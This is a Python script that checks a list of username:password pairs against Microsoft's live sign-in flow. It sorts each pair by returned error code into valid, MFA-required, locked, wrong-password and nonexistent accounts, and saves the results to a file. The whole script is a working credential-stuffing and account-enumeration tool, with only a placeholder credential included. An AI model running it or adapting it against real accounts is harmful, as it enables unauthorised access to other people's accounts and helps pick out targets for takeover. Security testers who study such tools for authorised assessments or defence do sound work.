import TP_RequestFlows
from TP_HTTP_Request_Response_Parser import TP_HTTP_RESPONSE_PARSER
import sys, re

Credentials = r"""
user@example.com:Password
"""



Credentials = list(dict.fromkeys(x.strip() for x in Credentials.split("\n") if x.strip()))

CredentialsNotExist = []
CredentialsPasswordIncorrect = []
CredentialsLocked = []
CredentialsTempLocked = []
CredentialsValid_CannotAccessApp = []
CredentialsValid_RequireMFA = []
CredentialsValid = []
CredentialsUnknownError = []

TenantID = "common"
client_id = "8c59ead7-d703-4a27-9e55-c96a0054c8d2"
redirect_uri = "https://myaccount.microsoft.com/shell/blank.html"
scope = "openid profile offline_access"

for Credential in Credentials:
	username, password = Credential.split(":", 1)
	print("[ %d/%d ] Trying to Sign-In Microsoft with username: \x1b[33m%s\x1b[0m and password: \x1b[33m%s\x1b[0m" % (Credentials.index(Credential) + 1, len(Credentials), username, password))

	update_object = {
		"1": {
			"PathParams": { "$0$": TenantID },
			"QueryParams": { "client_id": client_id, "redirect_uri": redirect_uri, "scope": scope }
		},
		"2": {
			"RequestBody": { "username": username }
		},
		"3": {
			"RequestBody": { "login": username, "passwd": password }
		},
		"5": {
			"RequestBody": { "client_id": client_id }
		}
	}

	result = TP_RequestFlows.run_flows(r".\TestData\Flows\Microsoft\Rules\Microsoft Credential Check.yaml", update_object=update_object, proxy_server={"type":"http", "host":"127.0.0.1", "port":8080})

	# The credential is valid and can access the application 
	if result["flow"] and result["success"]:
		print("[+] The credential is \x1b[32mVALID\x1b[0m and can access the application")
		CredentialsValid.append(Credential)
	else:
		try:
			if TP_HTTP_RESPONSE_PARSER(result["data"]["2"]["rawResponse"]).response_body.get("data||IfExistsResult")["value"] == 1:
				print("[!] The username is \x1b[31mNOT EXIST\x1b[0m.")
				CredentialsNotExist.append(Credential)
			else:
				ErrorCode = re.findall(",\"stsErrorCode\":\"(\\d+)\"", result["data"]["3"]["rawResponse"])[0]
				# The credential is valid but requires MFA.
				# 50074: Open your Authenticator app and approve the request. Enter the number if prompted.​​
				# 50074: Enter the code displayed in the authenticator app on your mobile device​​
				if ErrorCode in ["50074"]:
					print("[!] The credential is \x1b[33mVALID\x1b[0m but requires MFA.")
					CredentialsValid_RequireMFA.append(Credential)
				# The credential is valid but cannot access the application.
				# 50020: The credential is valid but the user does not exist in the Tenant.
				# 53003: Your sign-in was successful but does not meet the criteria to access this resource. For example, you might be signing in from a browser, app, or location that is restricted by your admin.
				elif ErrorCode in ["50020", "53003"]:
					print("[!] The credential is \x1b[33mVALID\x1b[0m but cannot access the application.")
					CredentialsValid_CannotAccessApp.append(Credential)
				# This username is temporarily locked. Please try again later.
				elif ErrorCode in ["50053"]:
					print("[!] The username is \x1b[31mTEMPORARILY LOCKED\x1b[0m.")
					CredentialsTempLocked.append(Credential)
				# This username is locked.
				elif ErrorCode in ["500571"]:
					print("[!] The username is \x1b[31mLOCKED\x1b[0m.")
					CredentialsLocked.append(Credential)
				# The password is incorrect.
				elif ErrorCode in ["50126"]:
					print("[!] The credential is \x1b[31mINCORRECT PASSWORD\x1b[0m.")
					CredentialsPasswordIncorrect.append(Credential)
				# This username does not exist.
				elif ErrorCode in ["50034", "50128"]:
					print("[!] The username is \x1b[31mNOT EXIST\x1b[0m.")
					CredentialsNotExist.append(Credential)
				# Unknown error code, the credential may be valid or invalid. Please check the credential manually.
				else:
					print("[!] The credential is \x1b[31mUNKNOWN ERROR\x1b[0m. Error code: %s" % ErrorCode)
					CredentialsUnknownError.append(Credential)
		except Exception as e:
			print("[!] The credential is \x1b[31mUNKNOWN ERROR\x1b[0m. Error: %s" % str(e))
			CredentialsUnknownError.append(Credential)
	print("\n")



class Tee:
	ANSI_ESCAPE = re.compile(r'\x1b\[[0-?]*[ -/]*[@-~]')

	def __init__(self, *streams):
		self.streams = streams

	def write(self, data):
		for i, stream in enumerate(self.streams):
			if i == 0:
				stream.write(data)
			else:
				stream.write(self.ANSI_ESCAPE.sub('', data))

			stream.flush()

	def flush(self):
		for stream in self.streams:
			stream.flush()


# Redirect stdout
original_stdout = sys.stdout

with open("results.txt", "w", encoding="utf-8") as output_file:
	sys.stdout = Tee(original_stdout, output_file)

	try:
		print("\n"+"#" * 64)
		print("[*] Total Credentials Not Exist: \x1b[31m%s\x1b[0m" % len(CredentialsNotExist))
		for cred in CredentialsNotExist:
			print("\x1b[31m%s\x1b[0m" % cred)
		print("#" * 64)


		print("\n"+"#" * 64)
		print("[*] Total Credentials with Incorrect Password: \x1b[31m%s\x1b[0m" % len(CredentialsPasswordIncorrect))
		for cred in CredentialsPasswordIncorrect:
			print("\x1b[31m%s\x1b[0m" % cred)
		print("#" * 64)

		print("\n"+"#" * 64)
		print("[*] Total Credentials Locked: \x1b[31m%s\x1b[0m" % len(CredentialsLocked))
		for cred in CredentialsLocked:
			print("\x1b[31m%s\x1b[0m" % cred)
		print("#" * 64)

		print("\n"+"#" * 64)
		print("[*] Total Credentials Temporarily Locked: \x1b[31m%s\x1b[0m" % len(CredentialsTempLocked))
		for cred in CredentialsTempLocked:
			print("\x1b[31m%s\x1b[0m" % cred)
		print("#" * 64)

		print("\n"+"#" * 64)
		print("[*] Total Credentials with Unknown Errors: \x1b[31m%s\x1b[0m" % len(CredentialsUnknownError))
		for cred in CredentialsUnknownError:
			print("\x1b[31m%s\x1b[0m" % cred)
		print("#" * 64)

		print("\n"+"#" * 64)
		print("[*] Total Credentials Valid but Cannot Access App: \x1b[33m%s\x1b[0m" % len(CredentialsValid_CannotAccessApp))
		for cred in CredentialsValid_CannotAccessApp:
			print("\x1b[33m%s\x1b[0m" % cred)
		print("#" * 64)

		print("\n"+"#" * 64)
		print("[*] Total Credentials Valid but Require MFA: \x1b[33m%s\x1b[0m" % len(CredentialsValid_RequireMFA))
		for cred in CredentialsValid_RequireMFA:
			print("\x1b[33m%s\x1b[0m" % cred)
		print("#" * 64)

		print("\n"+"#" * 64)
		print("[*] Total Credentials Valid: \x1b[32m%s\x1b[0m" % len(CredentialsValid))
		for cred in CredentialsValid:
			print("\x1b[32m%s\x1b[0m" % cred)
		print("#" * 64)

	finally:
		sys.stdout = original_stdout